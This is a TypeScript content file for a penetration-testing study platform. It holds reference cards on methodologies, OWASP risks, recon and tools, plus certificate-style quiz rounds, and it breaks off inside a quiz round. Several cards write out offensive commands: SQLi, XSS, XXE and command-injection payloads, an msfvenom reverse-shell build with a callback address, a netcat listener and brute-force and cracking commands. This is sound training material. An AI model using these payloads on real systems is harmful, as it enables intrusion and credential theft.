// Reference content for the study platform. The rota and daily tasks
// below are a generic EXAMPLE — replace them with your own schedule.

export interface Entry {
  cat: string;
  tag: string;
  title: string;
  body: string;
  cmd?: string;
  meta?: string;
  /* Labelled links out to the original source. When present, the card
     shows these instead of the "Practise in a lab" links — used by the
     AI Security entries, which point at references and courses rather
     than lab platforms. */
  links?: LabLink[];
}

export type LabLink = [string, string];

export interface QuizQuestion {
  course: string;
  q: string;
  options: string[];
  correct: number;
  explain: string;
}

export interface QuizRound {
  questions: QuizQuestion[];
}

export interface TopicGroup {
  id: string;
  label: string;
  items: string[];
}

export interface StudyTask {
  t: string;
  b: string;
  tab: string;
  label: string;
}

function LB(n: string, u: string): LabLink {
  return [n, u];
}


export const ENTRIES: Entry[] = [
  {cat:"methodology", tag:"Methodology", title:"OSSTMM 3 — ISECOM", body:"Operational security testing methodology built around five channels (human, physical, wireless, telecommunications, data networks) and measurable controls (the rav — risk assessment value). Best for structured, auditable tests.", meta:"Source: isecom.org · OSSTMM.3.pdf"},
  {cat:"methodology", tag:"Methodology", title:"PTES — Penetration Testing Execution Standard", body:"Seven phases from pre-engagement through reporting. The de-facto skeleton most engagement plans and report templates are built on.", meta:"pentest-standard.org"},
  {cat:"methodology", tag:"Methodology", title:"OWASP WSTG", body:"The Web Security Testing Guide: 100+ test cases in categories from information gathering (WSTG-INFO) to business logic (WSTG-BUSL). Use the IDs in your notes and reports.", meta:"owasp.org · WSTG"},
  {cat:"methodology", tag:"Methodology", title:"NIST SP 800-115", body:"US NIST's technical guide to information security testing and assessment — handy when a client asks which standard your process follows.", meta:"csrc.nist.gov"},
  {cat:"owasp", tag:"OWASP", title:"A03 Injection — SQLi first moves", body:"Test every parameter: ' OR '1'='1, time-based delays, and error probing. Then let sqlmap confirm and enumerate — but understand what it is doing before you run it.", cmd:"sqlmap -u \"https://example.com/item?id=1\" --batch --dbs"},
  {cat:"owasp", tag:"OWASP", title:"A01 Broken Access Control", body:"Change IDs in URLs and requests (IDOR), force-browse to admin paths, replay another user's token. Most real-world web findings live here.", meta:"Test: horizontal + vertical privilege checks"},
  {cat:"owasp", tag:"OWASP", title:"A07 Auth Failures", body:"Default credentials, credential stuffing lists (in scope only), session fixation, weak password reset flows and tokens that never expire.", meta:"Test: reset flow, lockout, session timeout"},
  {cat:"payloads", tag:"Payloads", title:"XSS — Cross-Site Scripting", body:"Start with a unique marker, find the reflection context (HTML, attribute, JS, URL), then pick the payload for that context. Payloads All The Things has per-context lists and filter bypasses.", cmd:"<scr"+"ipt>aler"+"t(document.domain)</scr"+"ipt>"},
  {cat:"payloads", tag:"Payloads", title:"SSRF — Server-Side Request Forgery", body:"Point URL parameters at internal addresses: cloud metadata (169.254.169.254), localhost admin ports, internal hostnames. Try encoding and redirect tricks when filtered.", cmd:"http://169.254.169.254/latest/meta-data/"},
  {cat:"payloads", tag:"Payloads", title:"XXE — XML External Entity", body:"When an app parses XML (uploads, SOAP, SVG), inject an external entity to read local files or hit internal services.", cmd:"<!DOCTYPE x [ <!ENTITY e SYSTEM \"file:///etc/passwd\"> ]>"},
  {cat:"payloads", tag:"Payloads", title:"File Upload bypasses", body:"Extension tricks (.php5, double extensions), magic-byte spoofing, content-type lies, and race conditions. Always pair with the web-shell handling rules in your scope.", meta:"Payloads All The Things · Upload Insecure Files"},
  {cat:"payloads", tag:"Payloads", title:"JWT attacks", body:"alg=none, weak HMAC secrets (try hashcat with a wordlist), kid injection, and RS256→HS256 confusion. Inspect tokens at jwt.io during recon.", cmd:"hashcat -a 0 -m 16500 token.txt rockyou.txt"},
  {cat:"payloads", tag:"Payloads", title:"Command Injection", body:"Separators ; | && $() and backticks in any field that reaches a shell — ping tools, converters, filename handling are classic spots.", cmd:"127.0.0.1; id"},
  {cat:"recon", tag:"Recon", title:"Nmap — full TCP sweep", body:"All ports, service and script detection, saved in every format. The -oA habit pays off when you write the report.", cmd:"nmap -p- -sV -sC -oA scan TARGET"},
  {cat:"recon", tag:"Recon", title:"Nmap — fast top ports first", body:"When time is short: top 1000 ports with version detection, then follow up deep on what answers.", cmd:"nmap -sV --top-ports 1000 TARGET"},
  {cat:"recon", tag:"Recon", title:"Subdomain enumeration", body:"Passive first (certificate transparency via subfinder), then resolve and probe what is alive with httpx.", cmd:"subfinder -d example.com | httpx -title -status-code"},
  {cat:"recon", tag:"Recon", title:"Directory & file discovery", body:"Gobuster with the dirbuster wordlists; watch status codes — 403s are interesting, not failures.", cmd:"gobuster dir -u https://example.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"},
  {cat:"recon", tag:"Recon", title:"DNS zone transfer check", body:"Old misconfiguration, still found: ask each nameserver for a full zone transfer.", cmd:"dig axfr @NS1 example.com"},
  {cat:"recon", tag:"Recon", title:"SMB enumeration", body:"List shares and users on Windows / Samba targets; null sessions still turn up in labs and legacy estates.", cmd:"enum4linux -a TARGET"},
  {cat:"tools", tag:"Tools", title:"Burp Suite", body:"The web tester's proxy: intercept, Repeater for manual testing, Intruder for fuzzing, Decoder for encoding work. Learn Repeater and HTTP history properly before extensions.", meta:"Kali: Applications → Web Application Analysis"},
  {cat:"tools", tag:"Tools", title:"Metasploit Framework", body:"Exploit database, payload generation (msfvenom) and post-exploitation modules. Verify the exploit matches the exact service version first.", cmd:"msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f elf -o shell.elf"},
  {cat:"tools", tag:"Tools", title:"Reverse shell listener", body:"Netcat listener for catching shells from lab targets; upgrade dumb shells with python pty as soon as you land.", cmd:"nc -lvnp 4444"},
  {cat:"tools", tag:"Tools", title:"Hashcat — password cracking", body:"Identify the hash type first (hashid), pick the right -m mode, start with rockyou before reaching for rules.", cmd:"hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt"},
  {cat:"tools", tag:"Tools", title:"Hydra — online brute force", body:"Noisy and slow by design of the target, not the tool: use small, targeted lists and only where the scope allows lockout risk.", cmd:"hydra -l admin -P passwords.txt ssh://TARGET"},
  {cat:"tools", tag:"Tools", title:"Wireshark / tcpdump", body:"Capture traffic to prove cleartext credentials or debug your own exploits. tcpdump on the box, Wireshark to read it.", cmd:"tcpdump -i eth0 -w capture.pcap host TARGET"},
  {cat:"linux", tag:"Linux", title:"Kali housekeeping", body:"Update the system, and snapshot your VM before an engagement or a big tool install — you will thank yourself.", cmd:"sudo apt update && sudo apt full-upgrade -y"},
  {cat:"linux", tag:"Linux", title:"Find SUID binaries", body:"First privilege-escalation check on a Linux target; cross-reference anything unusual with GTFOBins.", cmd:"find / -perm -4000 -type f 2>/dev/null"},
  {cat:"linux", tag:"Linux", title:"LinPEAS", body:"Automated Linux privilege-escalation enumeration: configs, cron, sudo, capabilities, credentials in files. Read its output critically — it is a checklist, not an answer.", meta:"github.com/peass-ng/PEASS-ng"},
  {cat:"linux", tag:"Linux", title:"Debian package basics", body:"Kali is Debian underneath: dpkg to inspect packages, apt to manage them, systemctl for services, journalctl for logs.", cmd:"dpkg -l | grep nmap; systemctl status ssh"},
  {cat:"linux", tag:"Linux", title:"Serve files to a target", body:"A quick HTTP server in your working directory — the standard way to pull LinPEAS or a shell onto a lab box.", cmd:"python3 -m http.server 8000"},
  {cat:"ai", tag:"AI Security", title:"OWASP Top 10 for LLM Applications 2025", body:"OWASP's ranked list of the ten critical risks in LLM applications: prompt injection, sensitive information disclosure, supply chain, data and model poisoning, improper output handling, excessive agency, system prompt leakage, vector and embedding weaknesses, misinformation, and unbounded consumption. The reference for naming and rating what you find in an LLM app.", meta:"OWASP GenAI Security Project · Free reference", links:[["OWASP Top 10 for LLM Applications 2025","https://genai.owasp.org/llm-top-10/"]]},
  {cat:"ai", tag:"AI Security", title:"Microsoft Learn — AI security fundamentals", body:"Free beginner learning path (3 modules, about 2 hours) on how AI security differs from traditional security: AI-specific attacks such as prompt injection and jailbreaking, the controls that apply to AI systems, and security testing for AI.", meta:"Microsoft Learn · Free · Beginner", links:[["AI security fundamentals — Microsoft Learn","https://learn.microsoft.com/en-us/training/paths/ai-security-fundamentals"]]},
  {cat:"ai", tag:"AI Security", title:"Microsoft Learn — Implement security for AI", body:"Free intermediate learning path that follows the fundamentals: implementing layered controls for AI workloads — discovering AI data risks, securing agent identities, runtime protection and guardrails — across Microsoft's security platform.", meta:"Microsoft Learn · Free · Intermediate", links:[["Implement security for AI — Microsoft Learn","https://learn.microsoft.com/en-us/training/paths/implement-ai-security"]]},
  {cat:"ai", tag:"AI Security", title:"Google Cloud — Introduction to Security in the World of AI", body:"Beginner Coursera course (about 2 hours) on the threats AI introduces and how to organise a defence against them, built around Google's Secure AI Framework (SAIF) for an AI security strategy.", meta:"Coursera · Google Cloud · Beginner · Google SAIF · Paid, financial aid available", links:[["Introduction to Security in the World of AI — Coursera","https://www.coursera.org/learn/introduction-to-security-in-the-world-of-ai"]]},
  {cat:"ai", tag:"AI Security", title:"PortSwigger — Web LLM attacks", body:"Free hands-on labs attacking LLM-powered web apps: prompt injection, leaking training data and system prompts, and abusing LLM integrations and APIs, theory first in the usual Academy style. The practical pair to the OWASP LLM Top 10 above.", meta:"PortSwigger Web Security Academy · Free labs · Apprentice–Expert", links:[["Web LLM attacks labs — PortSwigger","https://portswigger.net/web-security/llm-attacks"]]},
  {cat:"ai", tag:"AI Security", title:"AI in penetration testing", body:"Using AI as an assistant across an engagement: speeding up recon and OSINT, helping prioritise scan results and suggest exploitation paths, and drafting report findings — with the tester verifying everything, since AI output can be wrong or invented. Scope and authorisation rules apply exactly as without it.", meta:"Paid option: Generative AI for Penetration Testing: Red Team (Coursera / LearnQuest) · Beginner · ~4 hours", links:[["Generative AI for Penetration Testing: Red Team — Coursera (paid)","https://www.coursera.org/learn/generative-ai-for-penetration-testing-red-team"]]},
  {cat:"quiz", tag:"Certificate Quiz", title:"Course 1 — Foundations of Cybersecurity", body:"CIA triad, separation of duties, non-repudiation, least privilege, defense in depth, compliance (PCI DSS, HIPAA, GDPR, SOX, ISO/IEC 27001), NIST RMF and hybrid cryptography. Q1 of every daily quiz round.", meta:"Google Cybersecurity Certificate · Course 1 of 8"},
  {cat:"quiz", tag:"Certificate Quiz", title:"Course 2 — Play It Safe: Manage Security Risks", body:"Assets, threats and vulnerabilities; ALE / ARO / EF, RPO and RTO; risk treatment; control types; NIST CSF (Identify, Protect, Detect, Respond, Recover); SIEM tuning and SOAR. Q2 of every daily quiz round.", meta:"Google Cybersecurity Certificate · Course 2 of 8"},
  {cat:"quiz", tag:"Certificate Quiz", title:"Course 3 — Connect and Protect: Networks", body:"Ports and protocols (SSH 22, DNS 53, HTTPS 443, RDP 3389 and more), Layer 2 attacks, ARP, stateful firewalls, forward proxies, DMZ and PAT. Q3 of every daily quiz round.", meta:"Google Cybersecurity Certificate · Course 3 of 8"},
  {cat:"quiz", tag:"Certificate Quiz", title:"Course 4 — Tools of the Trade: Linux and SQL", body:"Linux CLI (ls -la, chmod, grep, piping, kill -9, tail -f, find, cut) and SQL (SELECT / WHERE, GROUP BY / HAVING, JOINs, ORDER BY / LIMIT, IS NULL, LIKE). Q4 of every daily quiz round.", meta:"Google Cybersecurity Certificate · Course 4 of 8"},
  {cat:"quiz", tag:"Certificate Quiz", title:"Course 5 — Assets, Threats, and Vulnerabilities", body:"Social engineering, web vulnerabilities (IDOR, XSS, CSRF, traversal), malware and delivery, credential stuffing, Pass-the-Hash, MITRE ATT&CK and CVSS v3.1. Q5 of every daily quiz round.", meta:"Google Cybersecurity Certificate · Course 5 of 8"},
  {cat:"quiz", tag:"Certificate Quiz", title:"Daily Quiz — how it works", body:"Five scenario questions per session, one per course, with a flashcard deck. Play the Daily round — five fresh questions every day — or Quiz v23 and Practice Rounds 24–27 in the Certificate Quiz section.", meta:"Example quiz · Courses 1–5 · Courses 6–8 not started in this example"}
];

export const OWASP: string[][] = [
  ["A01:2021","Broken Access Control","Users acting outside their permissions — IDOR, forced browsing, privilege escalation.","Test: swap object IDs, replay low-privilege tokens against admin endpoints."],
  ["A02:2021","Cryptographic Failures","Sensitive data exposed through weak or missing encryption, in transit or at rest.","Test: TLS config (testssl.sh), look for secrets in responses, cookies and backups."],
  ["A03:2021","Injection","SQL, NoSQL, OS command, LDAP and XSS — untrusted data sent to an interpreter.","Test: fuzz every input with metacharacters; confirm with sqlmap / manual payloads."],
  ["A04:2021","Insecure Design","Missing or ineffective controls designed-in from the start — flawed business logic.","Test: abuse the workflow, not just the code: limits, race conditions, price logic."],
  ["A05:2021","Security Misconfiguration","Default creds, verbose errors, unnecessary features, missing headers, open cloud storage.","Test: default accounts, /server-status, directory listing, header audit."],
  ["A06:2021","Vulnerable & Outdated Components","Libraries and frameworks with known CVEs — the scanner's home turf.","Test: fingerprint versions, check against CVE databases, verify exploitability."],
  ["A07:2021","Identification & Authentication Failures","Weak login, reset and session handling that lets attackers assume identities.","Test: default creds, reset-token entropy, session timeout and fixation."],
  ["A08:2021","Software & Data Integrity Failures","Unsigned updates, insecure deserialisation, CI/CD pipeline weaknesses.","Test: look for serialised objects (Java, PHP, Python pickle) in cookies and parameters."],
  ["A09:2021","Security Logging & Monitoring Failures","Breaches going undetected — no logs, no alerts, no audit trail.","Test: generate obvious attack noise and ask the blue team what they saw."],
  ["A10:2021","Server-Side Request Forgery (SSRF)","The server fetching attacker-chosen URLs — internal services and cloud metadata.","Test: URL parameters pointed at 169.254.169.254 and internal hostnames."]
];

export const COMMANDS: { t: string; c: string; n: string }[] = [
  {t:"Host discovery", c:"nmap -sn 10.10.10.0/24", n:"Ping sweep a lab subnet to find live hosts."},
  {t:"Full port scan", c:"nmap -p- -sV -sC -oA full TARGET", n:"Every TCP port, versions, default scripts, saved output."},
  {t:"UDP top ports", c:"nmap -sU --top-ports 50 TARGET", n:"SNMP, DNS, TFTP hide here — slow, so keep it narrow."},
  {t:"Web fingerprint", c:"whatweb https://example.com", n:"CMS, framework and server versions at a glance."},
  {t:"Nikto web scan", c:"nikto -h https://example.com", n:"Known-bad files, misconfig and outdated server checks."},
  {t:"WordPress scan", c:"wpscan --url https://example.com --enumerate p,t,u", n:"Plugins, themes and users on WordPress targets."},
  {t:"SMB shares", c:"smbclient -L //TARGET -N", n:"List shares with a null session."},
  {t:"Netcat banner grab", c:"nc -nv TARGET 25", n:"Connect and read the service banner by hand."},
  {t:"Search exploits", c:"searchsploit apache 2.4", n:"Search the local Exploit-DB copy for a fingerprinted version."},
  {t:"Update exploit DB", c:"searchsploit -u", n:"Refresh before an engagement, not during one."}
];

export const U: {
  psAll: string;
  psHome: string;
  psSqli: string;
  thm: string;
  thmBegin: string;
  thmJr: string;
  htbA: string;
  htb: string;
  bandit: string;
  juice: string;
  dvwa: string;
  webgoat: string;
  vulnhub: string;
  plab: string;
  pico: string;
} = {
  psAll:"https://portswigger.net/web-security/all-labs",
  psHome:"https://portswigger.net/web-security",
  psSqli:"https://portswigger.net/web-security/sql-injection",
  thm:"https://tryhackme.com/free-rooms",
  thmBegin:"https://tryhackme.com/beginner-path",
  thmJr:"https://tryhackme.com/resources/blog/jr-penetration-tester-learning-path-rebuilt-for-2026",
  htbA:"https://academy.hackthebox.com",
  htb:"https://hackthebox.com/",
  bandit:"https://overthewire.org/wargames/bandit/",
  juice:"https://owasp.org/projects/juice-shop",
  dvwa:"https://github.com/digininja/DVWA",
  webgoat:"https://owasp.org/www-project-webgoat/",
  vulnhub:"https://vulnhub.com/",
  plab:"https://pentesterlab.com",
  pico:"https://picoctf.org"
};

export const CAT_LABS: Record<string, LabLink[]> = {
  methodology:[LB("TryHackMe — Jr Penetration Tester path",U.thmJr),LB("HTB Academy",U.htbA),LB("VulnHub",U.vulnhub)],
  owasp:[LB("PortSwigger Academy — all labs",U.psAll),LB("OWASP Juice Shop",U.juice),LB("DVWA",U.dvwa)],
  payloads:[LB("PortSwigger Academy — all labs",U.psAll),LB("PentesterLab",U.plab),LB("OWASP Juice Shop",U.juice)],
  recon:[LB("TryHackMe — free rooms",U.thm),LB("HTB — Starting Point",U.htb),LB("HTB Academy",U.htbA)],
  tools:[LB("TryHackMe — free rooms",U.thm),LB("HTB Academy",U.htbA),LB("VulnHub",U.vulnhub)],
  linux:[LB("OverTheWire — Bandit",U.bandit),LB("TryHackMe — free rooms",U.thm),LB("HTB Academy",U.htbA)],
  quiz:[LB("TryHackMe — Beginner Path",U.thmBegin),LB("OverTheWire — Bandit",U.bandit),LB("picoCTF gym",U.pico)]
};

export const TITLE_LABS: [RegExp, LabLink[]][] = [
  [/OSSTMM|PTES|NIST SP/i,[LB("TryHackMe — Jr Penetration Tester path",U.thmJr),LB("HTB Academy — Pentesting Process",U.htbA)]],
  [/WSTG/i,[LB("PortSwigger Academy — all labs",U.psAll),LB("OWASP WebGoat",U.webgoat),LB("OWASP Juice Shop",U.juice)]],
  [/SQLi/i,[LB("PortSwigger — SQL injection labs",U.psSqli),LB("DVWA — SQLi module",U.dvwa),LB("PentesterLab",U.plab)]],
  [/Broken Access|IDOR/i,[LB("PortSwigger — Access control labs",U.psAll),LB("OWASP Juice Shop",U.juice)]],
  [/Auth Failures/i,[LB("PortSwigger — Authentication labs",U.psAll),LB("DVWA — Brute Force module",U.dvwa),LB("OWASP WebGoat",U.webgoat)]],
  [/XSS/i,[LB("PortSwigger — XSS labs",U.psAll),LB("DVWA — XSS modules",U.dvwa),LB("OWASP Juice Shop",U.juice)]],
  [/SSRF/i,[LB("PortSwigger — SSRF labs",U.psAll),LB("PentesterLab",U.plab),LB("OWASP Juice Shop",U.juice)]],
  [/XXE/i,[LB("PortSwigger — XXE labs",U.psAll),LB("PentesterLab",U.plab)]],
  [/File Upload/i,[LB("PortSwigger — File upload labs",U.psAll),LB("DVWA — File Upload module",U.dvwa),LB("HTB Academy — File Upload Attacks",U.htbA)]],
  [/JWT/i,[LB("PortSwigger — JWT labs",U.psAll),LB("PentesterLab",U.plab)]],
  [/Command Injection/i,[LB("PortSwigger — OS command injection labs",U.psAll),LB("DVWA — Command Injection module",U.dvwa)]],
  [/Nmap/i,[LB("TryHackMe — Nmap rooms",U.thm),LB("HTB Academy — Nmap module",U.htbA),LB("HTB — Starting Point",U.htb)]],
  [/Subdomain/i,[LB("TryHackMe — free rooms",U.thm),LB("HTB Academy — Footprinting",U.htbA)]],
  [/Directory & file|Gobuster/i,[LB("TryHackMe — free rooms",U.thm),LB("HTB Academy — Ffuf module",U.htbA)]],
  [/DNS zone/i,[LB("TryHackMe — free rooms",U.thm),LB("VulnHub",U.vulnhub)]],
  [/SMB enum/i,[LB("HTB — Dancing (SMB)",U.htb),LB("TryHackMe — free rooms",U.thm)]],
  [/Burp/i,[LB("PortSwigger Academy",U.psHome),LB("PortSwigger — all labs",U.psAll)]],
  [/Metasploit/i,[LB("TryHackMe — free rooms",U.thm),LB("VulnHub — Metasploitable-style VMs",U.vulnhub)]],
  [/Reverse shell/i,[LB("TryHackMe — free rooms",U.thm),LB("HTB — Starting Point",U.htb)]],
  [/Hashcat/i,[LB("TryHackMe — free rooms",U.thm),LB("HTB Academy — Password Attacks",U.htbA)]],
  [/Hydra/i,[LB("DVWA — Brute Force module",U.dvwa),LB("TryHackMe — free rooms",U.thm)]],
  [/Wireshark/i,[LB("TryHackMe — free rooms",U.thm),LB("picoCTF — Forensics",U.pico)]],
  [/SUID|LinPEAS/i,[LB("HTB Academy — Linux Privilege Escalation",U.htbA),LB("TryHackMe — Linux privesc rooms",U.thm)]],
  [/Kali housekeeping|Debian package|Serve files/i,[LB("OverTheWire — Bandit",U.bandit),LB("TryHackMe — Beginner Path",U.thmBegin)]],
  [/Course 1 /i,[LB("TryHackMe — Pre Security / Beginner Path",U.thmBegin)]],
  [/Course 2 /i,[LB("TryHackMe — free rooms",U.thm),LB("HTB Academy",U.htbA)]],
  [/Course 3 /i,[LB("TryHackMe — networking rooms",U.thm),LB("HTB — Starting Point (ports live)",U.htb)]],
  [/Course 4 /i,[LB("OverTheWire — Bandit",U.bandit),LB("PortSwigger — SQL injection labs",U.psSqli),LB("picoCTF gym",U.pico)]],
  [/Course 5 /i,[LB("PortSwigger Academy — all labs",U.psAll),LB("OWASP Juice Shop",U.juice),LB("DVWA",U.dvwa)]],
  [/Daily Quiz/i,[LB("OverTheWire — Bandit (Linux drill)",U.bandit),LB("HTB — Explosion (RDP) & Starting Point",U.htb),LB("PortSwigger Academy",U.psAll)]]
];

export const OWASP_LABS: Record<string, LabLink[]> = {
  "A01:2021":[["PortSwigger — Access control labs","https://portswigger.net/web-security/all-labs"],["OWASP Juice Shop","https://owasp.org/projects/juice-shop"]],
  "A02:2021":[["OWASP Juice Shop","https://owasp.org/projects/juice-shop"],["TryHackMe — free rooms","https://tryhackme.com/free-rooms"]],
  "A03:2021":[["PortSwigger — SQL injection labs","https://portswigger.net/web-security/sql-injection"],["DVWA — SQLi / XSS modules","https://github.com/digininja/DVWA"],["PentesterLab","https://pentesterlab.com"]],
  "A04:2021":[["PortSwigger — Business logic labs","https://portswigger.net/web-security/all-labs"],["OWASP Juice Shop","https://owasp.org/projects/juice-shop"]],
  "A05:2021":[["OWASP Juice Shop","https://owasp.org/projects/juice-shop"],["DVWA","https://github.com/digininja/DVWA"],["TryHackMe — free rooms","https://tryhackme.com/free-rooms"]],
  "A06:2021":[["TryHackMe — free rooms","https://tryhackme.com/free-rooms"],["HTB Academy","https://academy.hackthebox.com"]],
  "A07:2021":[["PortSwigger — Authentication labs","https://portswigger.net/web-security/all-labs"],["DVWA — Brute Force module","https://github.com/digininja/DVWA"],["OWASP WebGoat","https://owasp.org/www-project-webgoat/"]],
  "A08:2021":[["PortSwigger — Deserialization labs","https://portswigger.net/web-security/all-labs"],["OWASP Juice Shop","https://owasp.org/projects/juice-shop"]],
  "A09:2021":[["TryHackMe — SOC / defensive rooms","https://tryhackme.com/free-rooms"],["HTB Academy","https://academy.hackthebox.com"]],
  "A10:2021":[["PortSwigger — SSRF labs","https://portswigger.net/web-security/all-labs"],["PentesterLab","https://pentesterlab.com"],["OWASP Juice Shop","https://owasp.org/projects/juice-shop"]]
};

export const CMD_LABS: [RegExp, LabLink[]][] = [
  [/discovery|port scan|UDP/i,[LB("TryHackMe — Nmap rooms",U.thm),LB("HTB Academy — Nmap module",U.htbA)]],
  [/fingerprint|Nikto|WordPress/i,[LB("OWASP Juice Shop",U.juice),LB("PortSwigger Academy",U.psHome)]],
  [/SMB/i,[LB("HTB — Dancing (SMB)",U.htb),LB("TryHackMe — free rooms",U.thm)]],
  [/banner/i,[LB("OverTheWire — Bandit",U.bandit),LB("HTB — Starting Point",U.htb)]],
  [/exploit/i,[LB("VulnHub",U.vulnhub),LB("TryHackMe — free rooms",U.thm)]]
];

export const QUIZ_ROUNDS: Record<string, QuizRound> = {
  v23: {
    questions: [
      {course:"Course 1 — Compliance", q:"A healthcare software vendor is preparing to launch a cloud-based patient portal across the US and Europe and verifies that administrative, technical, and physical safeguards are mapped to statutory requirements and audit trails. Which domain encompasses aligning operations with external legal/regulatory standards?", options:["Compliance","Risk acceptance","Incident response","Cryptography"], correct:0, explain:"Compliance is the practice of adhering to internal standards and external laws, regulations, and frameworks (such as HIPAA and GDPR) to avoid legal penalties and protect data."},
      {course:"Course 2 — Security Controls", q:"During a security audit of a financial enterprise's payment processing infrastructure, which implementation represents an administrative control?", options:["Enforcing mandatory employee background checks and annual phishing awareness training","Installing a stateful firewall at the network perimeter","Enforcing full-disk encryption on all workstations","Installing biometric locks on the server room door"], correct:0, explain:"Administrative (managerial) controls consist of policies, procedures, training, and personnel screening, whereas firewalls/encryption are technical controls and locks/guards are physical controls."},
      {course:"Course 3 — Network Troubleshooting", q:"Workstations on a branch subnet can ping local IPv4 addresses and 8.8.8.8, but web browsers fail to load websites when typing domain names. Which component is most likely misconfigured?", options:["Domain Name System (DNS) server configuration","DHCP address pool","Default gateway routing table","Stateful firewall inspection rules"], correct:0, explain:"Successful IP-level pings (8.8.8.8) confirm routing and Layer 3 connectivity are working; failure only when using domain names isolates the fault to DNS name resolution."},
      {course:"Course 4 — Linux CLI", q:"Which Linux command extracts and displays only the first column (usernames) and seventh column (login shells), separated by colons (:), from /etc/passwd?", options:["cut -d ':' -f 1,7 /etc/passwd","grep -f 1,7 /etc/passwd","cut -d ',' -f 1,7 /etc/passwd","head -n 1,7 /etc/passwd"], correct:0, explain:"The cut utility extracts specific fields (-f 1,7) from delimited text files using the specified delimiter (-d ':')."},
      {course:"Course 5 — Lateral Movement", q:"An attacker compromises a DMZ web server, extracts cached NTLM password hashes from memory, and authenticates across internal Windows workstations without cracking the plaintext passwords. Which technique is this?", options:["Pass-the-Hash (PtH)","Credential stuffing","Pass-the-Ticket","Kerberoasting"], correct:0, explain:"Pass-the-Hash allows an attacker to authenticate directly to remote Windows services using a captured NTLM hash instead of the underlying cleartext password."}
    ]
  },
  practice24: {
    questions: [
      {course:"Course 1 — CIA Triad", q:"A DDoS flood overwhelms a retailer's website on its busiest trading day. No customer data is read or altered, but legitimate customers cannot reach the site for six hours. Which leg of the CIA triad is primarily impacted?", options:["Availability","Confidentiality","Integrity","Non-repudiation"], correct:0, explain:"Availability means authorised users can access systems and data when needed. A DoS/DDoS that takes a service offline hits Availability — Confidentiality is about preventing unauthorised disclosure, which did not happen here."},
      {course:"Course 2 — Quantitative Risk", q:"An asset is valued at $100,000 with an exposure factor of 30%, and the threat is expected once per year (ARO = 1.0). Using SLE = AV × EF and ALE = SLE × ARO, what is the Annualised Loss Expectancy?", options:["$30,000","$100,000","$3,000","$130,000"], correct:0, explain:"SLE = AV × EF = $100,000 × 0.30 = $30,000. ALE = SLE × ARO = $30,000 × 1.0 = $30,000 per year — the figure used to judge whether a control costing less than that is worth buying."},
      {course:"Course 3 — Remote Access Ports", q:"You need an encrypted command-line session to administer a remote Linux server. Which protocol and TCP port do you use?", options:["SSH on TCP port 22","RDP on TCP port 3389","Telnet on TCP port 23","HTTPS on TCP port 443"], correct:0, explain:"SSH (TCP 22) gives an encrypted CLI session — SFTP also runs over 22. RDP (TCP 3389) is the graphical Windows desktop protocol, and Telnet (TCP 23) is the unencrypted command-line protocol SSH replaced."},
      {course:"Course 4 — SQL", q:"A SOC analyst wants to list each source IP that generated more than 5 failed login events in the logs table, highest count first. Which clause correctly filters the grouped results?", options:["GROUP BY source_ip HAVING COUNT(*) > 5 ORDER BY COUNT(*) DESC","WHERE COUNT(*) > 5 GROUP BY source_ip","GROUP BY source_ip WHERE attempts > 5 LIMIT 5","HAVING source_ip > 5 ORDER BY source_ip"], correct:0, explain:"WHERE filters rows before grouping; HAVING filters groups after GROUP BY and aggregation — so a condition on COUNT(*) belongs in HAVING, with ORDER BY ... DESC for highest first."},
      {course:"Course 5 — Web Vulnerabilities", q:"An attacker posts a comment containing a script on a forum. The comment is saved in the database, and the script now runs in the browser of every user who views that page. Which vulnerability is this?", options:["Stored (persistent) XSS","Reflected XSS","CSRF","Directory traversal"], correct:0, explain:"Stored XSS persists the payload on the server (here, in the database) so it fires for every later visitor. Reflected XSS only fires when a victim follows a crafted link; CSRF tricks a logged-in browser into making a request; traversal reads files outside the web root."}
    ]
  },
  practice25: {
    questions: [
      {course:"Course 1 — Separation of Duties", q:"In a small finance team, one clerk can both create a new supplier in the payment system and approve a payment to that same supplier, with no second person involved. Which security principle is being violated?", options:["Separation of duties","Principle of least privilege","Defense in depth","Non-repudiation"], correct:0, explain:"Separation of duties splits a sensitive task between two or more people so no single person can complete — and conceal — it alone. Creating a supplier and approving payment to that supplier are the two halves of a classic fraud, so they must sit with different people. Least privilege is about having only the access a job needs; defense in depth is layering controls; non-repudiation is about proving who did an action."},
      {course:"Course 2 — Recovery Objectives", q:"A business backs up its database every 4 hours. After an outage it must have its systems running again within 8 hours. Which value is the Recovery Point Objective (RPO)?", options:["4 hours — the maximum data-loss window set by how often backups run","8 hours — the maximum time allowed to restore service","Once per year — how often the outage is expected","The cost of the outage per hour"], correct:0, explain:"RPO is about data loss measured in time: with backups every 4 hours, the worst case loses the last 4 hours of data, so RPO is 4 hours. The 8-hour figure is the Recovery Time Objective (RTO) — how long restoration may take. Mixing RPO and RTO up swaps a data-loss limit for a downtime limit."},
      {course:"Course 3 — Network Segmentation", q:"A company places its public web server in a separate screened subnet. The internal database sits on the private network and cannot be reached directly from the internet; the firewall only allows the web server to reach the database on one specific port. What is that screened subnet called?", options:["A DMZ (demilitarised zone)","A VLAN trunk","Port Address Translation (PAT)","A forward proxy"], correct:0, explain:"A DMZ is a segmented subnet that hosts public-facing services and buffers them from the trusted internal network, so a compromised web server does not give direct access to internal systems like the database. PAT translates addresses, and a forward proxy makes requests on behalf of clients — neither is the name of the subnet itself."},
      {course:"Course 4 — Linux Permissions", q:"A configuration file must be readable and writable by its owner, readable only by its group, and completely inaccessible to everyone else. Which permission setting achieves this?", options:["chmod 640","chmod 777","chmod 444","chmod 751"], correct:0, explain:"Each digit is owner, group, others, and read = 4, write = 2, execute = 1. Owner needs read + write = 6, group needs read only = 4, others need nothing = 0, giving 640 (-rw-r-----). 777 gives everyone full access, 444 makes it read-only for all including the owner, and 751 gives others execute access they should not have."},
      {course:"Course 5 — Web Vulnerabilities", q:"Logged in as customer 1042, you change the account number in a billing URL from 1042 to 1043 and are shown another customer's invoice, with no further check. Which vulnerability is this?", options:["IDOR — Insecure Direct Object Reference","Stored XSS","CSRF","Directory traversal"], correct:0, explain:"IDOR is a broken access control flaw: the application uses a user-supplied object reference (here, the account number) without checking that the requester is authorised for that object. The fix is a server-side authorisation check on every object access, not hiding or randomising the numbers alone."}
    ]
  },
  practice26: {
    questions: [
